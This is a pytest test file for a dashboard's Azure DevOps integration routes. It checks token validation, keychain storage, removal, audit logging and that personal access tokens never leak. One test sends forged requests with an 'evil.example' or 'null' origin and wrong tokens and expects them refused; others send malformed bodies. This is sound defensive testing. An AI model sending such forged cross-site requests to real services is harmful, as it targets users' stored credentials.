        "print(sorted(m for m in sys.modules if m in ('agentflow.forge_github', 'agentflow.tracker_github')))\n"
    )
    done = subprocess.run([sys.executable, "-I", "-c", code, str(dash.flow.root), str(dash.flow.cfg.path)],
                          cwd=dash.flow.root, capture_output=True, text=True, timeout=180, env=dict(os.environ))
    assert done.returncode == 0, done.stderr
    assert done.stdout.strip().splitlines()[-1] == "[]"


# --------------------------------------------------------------------------- integrations: the Azure routes (issue-156, A2 C7)

AZURE_ORG_URL = "https://dev.azure.com/contoso"
AZURE_TEST = "/api/user-config/azure/test"
AZURE_TOKEN = "/api/user-config/azure/token"
AZURE_REMOVE = "/api/user-config/azure/remove"
CONN_DATA = "/contoso/_apis/connectionData"
SCOPE_PATHS = (("GET", "/contoso/Fabrikam/_apis/git/repositories"), ("GET", "/contoso/Fabrikam/_apis/build/builds"),
               ("POST", "/contoso/Fabrikam/_apis/wit/wiql"))


@pytest.fixture
def ado(tmp_path, monkeypatch):
    """A scripted Azure DevOps (the seam points at it), the fake `security` tool first on PATH, a temp HOME."""
    from agentflow import token_store
    from fake_ado import FakeAdo, env

    home = tmp_path / "ado-home"
    home.mkdir()
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("PATH", os.pathsep.join([str(AGENTFLOW / "tests" / "bin"), os.environ["PATH"]]))
    monkeypatch.setattr(token_store, "platform_name", lambda: "darwin")
    with FakeAdo() as fake:
        for key, value in env(fake).items():
            monkeypatch.setenv(key, value)
        fake.keychain = home / ".fake-keychain"
        yield fake


def ado_replies(fake, *, code: int = 200, build: int = 200, wit: int = 200, data: int = 200) -> None:
    """Script `connectionData` and the three scope probes (one status each)."""
    fake.reply("GET", CONN_DATA, data, {"authenticatedUser": {}})
    for (method, path), status in zip(SCOPE_PATHS, (code, build, wit)):
        fake.reply(method, path, status, {"value": [], "workItems": []} if status == 200 else {"message": "no"})


def stored_token(fake, value: str | None = None) -> None:
    from fake_ado import SENTINEL

    fake.keychain.mkdir(parents=True, exist_ok=True)
    (fake.keychain / "agentflow-ado-contoso").write_text(value or SENTINEL, encoding="utf-8")


def integrations_log() -> list[dict]:
    from agentflow import integrations_view

    path = integrations_view.log_path()
    return [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines()] if path.exists() else []


def azure_post(dash, route: str, body) -> tuple[int, dict]:
    status, _, raw = dash.post(f"/api/user-config/azure/{route}", body)
    return status, payload(raw)


@pytest.mark.parametrize("route", ["test", "token", "remove"])
def test_azure_routes_need_the_token_and_same_site(dash, route):
    azure_user()
    path = f"/api/user-config/azure/{route}"
    body = {"url": AZURE_URL, "pat": "x", "base_sha256": "0" * 64, "confirm": True}
    assert dash.post(path, body, token=None)[0] == 403
    assert dash.post(path, body, token="wrong")[0] == 403
    assert dash.post(path, body, headers={"Origin": "https://evil.example"})[0] == 403
    assert dash.post(path, body, headers={"Origin": "null"})[0] == 403


@pytest.mark.parametrize("route", ["test", "token"])  # `remove` answers while off (test_dashboard_connect_azure.py)
def test_azure_routes_404_with_azure_off(dash, route):
    path = f"/api/user-config/azure/{route}"
    assert dash.get(path)[0] == 404
    for body in ({"url": AZURE_URL}, b"[", b"x" * 100000):  # no body is read: not a 400, 413 or 415
        status, _, raw = dash.post(path, body)
        assert (status, payload(raw)) == (404, {"error": "not found"})
    assert dash.post(path, b"{}", headers={"Content-Type": "text/plain"})[0] == 404
    azure_user()  # on: the same route answers (a GET is still no route)
    assert dash.get(path)[0] == 404
    assert dash.post(path, {"url": "not a url"})[0] == 400


def test_body_limits(dash):
    from fake_ado import SENTINEL

    azure_user()
    cases = [
        (b'{"url": "' + b"x" * 4090 + b'"}', "the body must be at most 4096 bytes"),
        (b"[]", "the body must be a JSON object"),
        (b"\xff\xfe{", "the body must be a JSON object"),
        (b"[" * 4000, "the body must be a JSON object"),
        (json.dumps({"url": AZURE_URL, SENTINEL: 1}).encode(), "the body has a key this route does not take"),
        (json.dumps({"url": AZURE_URL, "pat": 5}).encode(), "pat has the wrong type"),
        (json.dumps({"url": True}).encode(), "url has the wrong type"),
        (json.dumps({"pat": "x"}).encode(), "url is required"),
    ]
    for raw, text in cases:
        status, _, body = dash.post(AZURE_TEST, raw)
        assert (status, payload(body)) == (400, {"error": text}), text


def test_test_route_rows(dash, ado):
    from fake_ado import SENTINEL, leaks

    azure_user()
    ado_replies(ado)
    status, body = azure_post(dash, "test", {"url": AZURE_URL, "pat": SENTINEL})
    assert status == 200 and body["ok"] is True
    assert [(row["name"], row["status"]) for row in body["checks"]] == [("ado token valid", "ok")] + [("ado scopes", "ok")] * 3
    assert [row["detail"] for row in body["checks"][1:]] == ["Code scope ok", "Build scope ok", "Work Items scope ok"]
    assert all(set(row) == {"name", "status", "detail", "fix"} for row in body["checks"])
    assert not leaks(json.dumps(body)) and integrations_log() == []  # a pasted PAT leaves no log line
    token = base64.b64encode(f":{SENTINEL}".encode()).decode()
    assert {request["headers"]["authorization"] for request in ado.requests} == {f"Basic {token}"}
    status, body = azure_post(dash, "test", {"url": AZURE_ORG_URL, "pat": SENTINEL})  # no project: connectionData alone
    assert status == 200 and body["ok"] is True
    assert [(row["name"], row["status"], row["detail"]) for row in body["checks"]] == [
        ("ado token valid", "ok", "Azure DevOps accepts the token"),
        ("ado scopes", "warn", "checked per repository by doctor")]
    assert len(ado.requests) == 4 + 1 and integrations_log() == []
    status, body = azure_post(dash, "test", {"url": AZURE_URL})  # no pat, and no stored token either
    assert status == 200 and body["ok"] is False
    assert [(row["name"], row["status"]) for row in body["checks"]] == [("ado token", "fail")]
    assert "agentflow-ado" not in json.dumps(body) and integrations_log() == []


def test_a_stored_token_test_is_logged(dash, ado):
    from fake_ado import SENTINEL, leaks

    azure_user()
    stored_token(ado)
    ado_replies(ado, wit=401)
    status, body = azure_post(dash, "test", {"url": AZURE_URL})
    assert status == 200 and body["ok"] is False
    assert [row["status"] for row in body["checks"]] == ["ok", "ok", "ok", "fail"]
    token = base64.b64encode(f":{SENTINEL}".encode()).decode()
    assert {request["headers"]["authorization"] for request in ado.requests} == {f"Basic {token}"}
    (line,) = integrations_log()
    assert {k: v for k, v in line.items() if k != "at"} == {
        "event": "ado_connection_tested", "org": "contoso", "ok": False, "scopes": ["Code", "Build"]}
    assert integrations_view_parse(line["at"]) and not leaks(json.dumps(line), json.dumps(body))


def integrations_view_parse(text: str) -> bool:
    from agentflow.events import parse_iso

    return parse_iso(text) is not None


def test_test_route_refuses_what_it_cannot_test(dash, ado):
    azure_user()
    assert azure_post(dash, "test", {"url": "https://example.com/contoso"})[0] == 400  # not an Azure DevOps URL
    assert azure_post(dash, "test", {"url": "https://dev.azure.com/other"})[0] == 400  # no pat, no such connection
    ado_replies(ado)
    from fake_ado import SENTINEL

    assert azure_post(dash, "test", {"url": "https://dev.azure.com/other", "pat": SENTINEL})[0] == 200  # a pat needs none


def test_token_stored_only_after_a_pass(dash, ado, monkeypatch):
    from fake_ado import SENTINEL, leaks

    azure_user()
    azure_repos(dash, monkeypatch)
    ado.reply("GET", CONN_DATA, 200, {})
    ado.reply("GET", SCOPE_PATHS[0][1], 401, {"message": "no"})  # the first test: Code refused; then it passes
    ado.reply("GET", SCOPE_PATHS[0][1], 200, {"value": []})
    ado.reply("GET", SCOPE_PATHS[1][1], 200, {"value": []})
    ado.reply("POST", SCOPE_PATHS[2][1], 200, {"workItems": []})
    status, body = azure_post(dash, "token", {"url": AZURE_URL, "pat": SENTINEL})
    assert status == 400 and body["error"] == "the token did not pass; nothing was stored"
    assert [row["status"] for row in body["checks"]] == ["ok", "fail", "ok", "ok"]
    assert not ado.keychain.exists() and integrations_log() == []
    status, body = azure_post(dash, "token", {"url": AZURE_URL, "pat": SENTINEL})
    assert status == 200 and body["ok"] is True and body["stored"] is True
    assert [row["status"] for row in body["checks"]] == ["ok"] * 4
    assert (ado.keychain / "agentflow-ado-contoso").read_text(encoding="utf-8").strip() == SENTINEL
    (line,) = integrations_log()
    assert {k: v for k, v in line.items() if k != "at"} == {
        "event": "ado_token_replaced", "org": "contoso", "scopes": ["Code", "Build", "Work Items"]}
    assert not leaks(json.dumps(body), json.dumps(line))
    shown = azure_user_status(dash)  # the panel's facts now come from that line
    assert shown["stored"] is True and shown["scopes"] == ["Code", "Build", "Work Items"]


def azure_user_status(dash) -> dict:
    (shown,) = payload(dash.get("/api/user-config")[2])["integrations"]["azure_devops"]["connections"]
    return shown


def test_a_scope_no_repository_needs_does_not_block_the_token(dash, ado, monkeypatch):
    """The pass rule: only the scopes a live repository matched to the connection needs can stop a store."""
    from agentflow import integrations
    from fake_ado import SENTINEL

    azure_user()
    azure_repos(dash, monkeypatch)
    dash.server.cfg = dataclasses.replace(dash.server.cfg, hosts=integrations.Hosts("azure_repos", "github"))
    ado_replies(ado, wit=401)  # Work Items is not needed here
    status, body = azure_post(dash, "token", {"url": AZURE_URL, "pat": SENTINEL})
    assert status == 200 and [row["status"] for row in body["checks"]] == ["ok", "ok", "ok", "fail"]
    assert (ado.keychain / "agentflow-ado-contoso").exists()


def test_a_connection_no_repository_matches_needs_only_connection_data(dash, ado):
    from fake_ado import SENTINEL

    azure_user()  # the dashboard's repository is a GitHub one: no live repository uses this connection
    ado_replies(ado, code=401, build=401, wit=401)
    status, body = azure_post(dash, "token", {"url": AZURE_URL, "pat": SENTINEL})
    assert status == 200 and body["stored"] is True
    assert [row["status"] for row in body["checks"]] == ["ok", "fail", "fail", "fail"]  # shown, never blocking
    write_user(f"azure_devops:\n  enabled: true\n  connections:\n    - url: {AZURE_ORG_URL}\n")  # organization only
    ado.keychain.joinpath("agentflow-ado-contoso").unlink()
    status, body = azure_post(dash, "token", {"url": AZURE_ORG_URL, "pat": SENTINEL})
    assert status == 200 and [(row["name"], row["status"]) for row in body["checks"]] == [
        ("ado token valid", "ok"), ("ado scopes", "warn")]
    assert (ado.keychain / "agentflow-ado-contoso").exists()


def test_token_route_tool_errors(dash, ado, monkeypatch):
    from agentflow import token_store
    from fake_ado import SENTINEL, leaks

    ado_replies(ado)
    write_user("azure_devops:\n  enabled: true\n  connections:\n"
               f"    - url: {AZURE_URL}\n      token: env:ADO_PAT\n")
    status, body = azure_post(dash, "token", {"url": AZURE_URL, "pat": SENTINEL})
    assert status == 409 and "ADO_PAT" in body["error"] and "never stored" in body["error"]
    assert ado.requests == [] and not leaks(json.dumps(body))  # refused before any request
    azure_user()
    real = token_store.keychain_tool
    monkeypatch.setattr(token_store, "keychain_tool", lambda: None)
    status, body = azure_post(dash, "token", {"url": AZURE_URL, "pat": SENTINEL})
    assert status == 409 and "no supported keychain" in body["error"] and not leaks(json.dumps(body))
    assert not ado.keychain.exists() and integrations_log() == []
    monkeypatch.setattr(token_store, "keychain_tool", real)
    assert azure_post(dash, "token", {"url": AZURE_URL, "pat": "short"})[0] == 400  # a PAT's shape, no echo
    assert azure_post(dash, "token", {"url": "https://dev.azure.com/other", "pat": SENTINEL})[0] == 400  # no connection


def test_remove_needs_confirm(dash, ado):
    from fake_ado import SENTINEL

    azure_user()
    stored_token(ado)
    sha = user_get(dash)["sha256"]
    sent = {"base_sha256": sha, "url": AZURE_URL}
    assert azure_post(dash, "remove", sent)[0] == 400
    assert azure_post(dash, "remove", {**sent, "confirm": False})[0] == 400
    assert azure_post(dash, "remove", {**sent, "confirm": "yes"})[0] == 400
    assert azure_post(dash, "remove", {**sent, "confirm": True, "url": "https://dev.azure.com/nobody"})[0] == 400
    assert (ado.keychain / "agentflow-ado-contoso").read_text(encoding="utf-8") == SENTINEL and integrations_log() == []
    status, body = azure_post(dash, "remove", {**sent, "confirm": True})
    assert status == 200 and body["ok"] is True and body["token_forgotten"] is True and "error" not in body
    assert body["sha256"] != sha and set(body) >= {"restart", "rescanned"}
    assert layers.load_user_settings().azure_devops.get("connections") == []
    assert layers.load_user_settings().azure_devops["enabled"] is True
    assert not (ado.keychain / "agentflow-ado-contoso").exists()
    (line,) = integrations_log()
    assert {k: v for k, v in line.items() if k != "at"} == {"event": "ado_token_removed", "org": "contoso"}


def test_remove_keeps_a_token_another_connection_shares(dash, ado):
    azure_user()
    write_user(f"azure_devops:\n  enabled: true\n  connections:\n    - url: {AZURE_URL}\n    - url: {AZURE_ORG_URL}\n")
    stored_token(ado)
    status, body = azure_post(dash, "remove", {"base_sha256": user_get(dash)["sha256"], "url": AZURE_URL, "confirm": True})
    assert status == 200 and body["token_forgotten"] is False and "error" not in body
    assert (ado.keychain / "agentflow-ado-contoso").exists()  # the organization-wide connection still uses it
    (kept,) = layers.load_user_settings().azure_devops["connections"]
    assert kept == {"url": AZURE_ORG_URL}


def test_remove_with_a_stale_hash_forgets_nothing(dash, ado):
    azure_user()
    stored_token(ado)
    from conftest import user_config_file

    before = user_config_file().read_text(encoding="utf-8")
    status, body = azure_post(dash, "remove", {"base_sha256": "0" * 64, "url": AZURE_URL, "confirm": True})
    assert status == 409 and "token_forgotten" not in body
    assert user_config_file().read_text(encoding="utf-8") == before
    assert (ado.keychain / "agentflow-ado-contoso").exists() and integrations_log() == []


def test_remove_forget_failure_still_saves(dash, ado):
    azure_user()
    stored_token(ado)
    (ado.keychain / "fail").write_text("", encoding="utf-8")  # the fake keychain tool exits 1 from now on
    status, body = azure_post(dash, "remove", {"base_sha256": user_get(dash)["sha256"], "url": AZURE_URL, "confirm": True})
    assert status == 200 and body["ok"] is True and body["token_forgotten"] is False
    assert "keychain tool failed" in body["error"] and "contoso" in body["error"]
    assert layers.load_user_settings().azure_devops.get("connections") == []  # the connection is gone anyway
    assert (ado.keychain / "agentflow-ado-contoso").exists()
    assert integrations_log() == []  # the token is still there, so no `ado_token_removed`


# ---------------------------------------------------------------- `token: az_cli` (issue-163, Task 5)


def az_user() -> None:
    write_user(f"github:\n  enabled: true\nazure_devops:\n  enabled: true\n  connections:\n"
               f"    - url: {AZURE_URL}\n      token: az_cli\n")


@pytest.fixture
def az(ado, tmp_path, monkeypatch):
    """`ado` with an `az_cli` connection and the fake `az` signed in (its token is `AZ_SENTINEL`); the fake REST side
    answers 401 to any other `Authorization` header."""
    import fake_az
    from fake_ado import AZ_SENTINEL

    az_user()
    ado.require_auth(f"Bearer {AZ_SENTINEL}")
    return fake_az.install(monkeypatch, tmp_path / "azcfg")


def az_tokens(az) -> int:
    return sum(1 for call in az.calls() if "get-access-token" in call["argv"])


def test_azure_test_az_cli_runs_az_and_the_checks(dash, ado, az):
    from fake_ado import AZ_SENTINEL, leaks

    ado_replies(ado)
    status, body = azure_post(dash, "test", {"url": AZURE_URL})
    assert status == 200 and body["ok"] is True
    assert [(row["name"], row["status"]) for row in body["checks"]] == [("ado token valid", "ok")] + [("ado scopes", "ok")] * 3
    assert az_tokens(az) == 1
    assert {request["headers"]["authorization"] for request in ado.requests} == {f"Bearer {AZ_SENTINEL}"}
    (line,) = integrations_log()
    assert {k: v for k, v in line.items() if k != "at"} == {
        "event": "ado_connection_tested", "org": "contoso", "ok": True, "scopes": ["Code", "Build", "Work Items"]}
    assert not leaks(json.dumps(body), json.dumps(line))


def test_azure_test_az_cli_signed_out(dash, ado, az):
    from fake_ado import leaks

    ado_replies(ado)
    az.script([{"exit": 1}])
    status, body = azure_post(dash, "test", {"url": AZURE_URL})
    assert status == 200 and body["ok"] is False
    (row,) = body["checks"]
    assert (row["name"], row["status"]) == ("ado token", "fail") and "az login" in row["fix"]
    assert ado.requests == [] and not leaks(json.dumps(body))


def test_azure_test_az_cli_refuses_a_pat(dash, ado, az):
    from fake_ado import SENTINEL, leaks

    ado_replies(ado)
    status, body = azure_post(dash, "test", {"url": AZURE_URL, "pat": SENTINEL})
    assert (status, body) == (400, {"error": "this connection signs in with the Azure CLI; it takes no PAT"})
    assert ado.requests == [] and az.calls() == [] and integrations_log() == []
    assert not leaks(json.dumps(body))


def test_azure_test_refusal_order(dash, ado, az):
    from agentflow import integrations_view

    assert azure_post(dash, "test", {"url": "https://example.com/contoso", "pat": "x"}) == (
        400, {"error": integrations_view.URL_REFUSED})
    assert azure_post(dash, "test", {"url": AZURE_URL, "pat": "short"}) == (400, {"error": integrations_view.BAD_PAT})
    assert ado.requests == [] and az.calls() == []


def test_azure_token_az_cli_is_409(dash, ado, az):
    from fake_ado import SENTINEL, leaks

    ado_replies(ado)
    status, body = azure_post(dash, "token", {"url": AZURE_URL, "pat": SENTINEL})
    assert (status, body) == (409, {"error": "The connection for contoso signs in with the Azure CLI; nothing is stored. "
                                             "Change its token source to save a PAT."})
    assert ado.requests == [] and az.calls() == []
    assert not ado.keychain.exists() and not any(t.name.startswith("ado-") for t in token_dir().glob("*"))
    assert integrations_log() == [] and not leaks(json.dumps(body))


def token_dir():
    from agentflow import ado_auth

    return ado_auth.token_file("contoso").parent


def test_azure_remove_az_cli_keeps_a_stored_pat(dash, ado, az):
    from fake_ado import SENTINEL

    stored_token(ado)  # a PAT left in the keychain for the same organization
    status, body = azure_post(dash, "remove", {"base_sha256": user_get(dash)["sha256"], "url": AZURE_URL, "confirm": True})
    assert status == 200 and body["token_forgotten"] is False and "error" not in body
    assert (ado.keychain / "agentflow-ado-contoso").read_text(encoding="utf-8") == SENTINEL
    assert integrations_log() == []  # no `ado_token_removed`
    assert layers.load_user_settings().azure_devops.get("connections") == []


def test_user_status_az_cli_token(dash, ado, az):
    shown = azure_user_status(dash)
    assert shown["token"] == "az_cli" and shown["stored"] is False


def test_no_route_leaks(dash, ado, capsys):
    from fake_ado import SENTINEL, leaks

    azure_user()
    ado_replies(ado)
    sent: list[bytes] = []
    for route, body in (("test", {"url": AZURE_URL, "pat": SENTINEL}), ("token", {"url": AZURE_URL, "pat": SENTINEL}),
                        ("test", {"url": AZURE_URL}), ("test", {"url": AZURE_URL, "pat": 5}),
                        ("token", {"url": "https://dev.azure.com/other", "pat": SENTINEL}),
                        ("remove", {"base_sha256": "0" * 64, "url": AZURE_URL, "confirm": True}),
                        ("remove", {"base_sha256": user_get(dash)["sha256"], "url": AZURE_URL, "confirm": True})):
        status, _, raw = dash.post(f"/api/user-config/azure/{route}", body)
        sent.append(raw)
        assert status in (200, 400, 409)
    state = pack.user_state_root()
    held = "".join(path.read_text(encoding="utf-8", errors="replace") for path in state.rglob("*") if path.is_file())
    assert held and not leaks(held)  # nothing under the user state folder holds the token
    assert not leaks(*sent, capsys.readouterr().err)
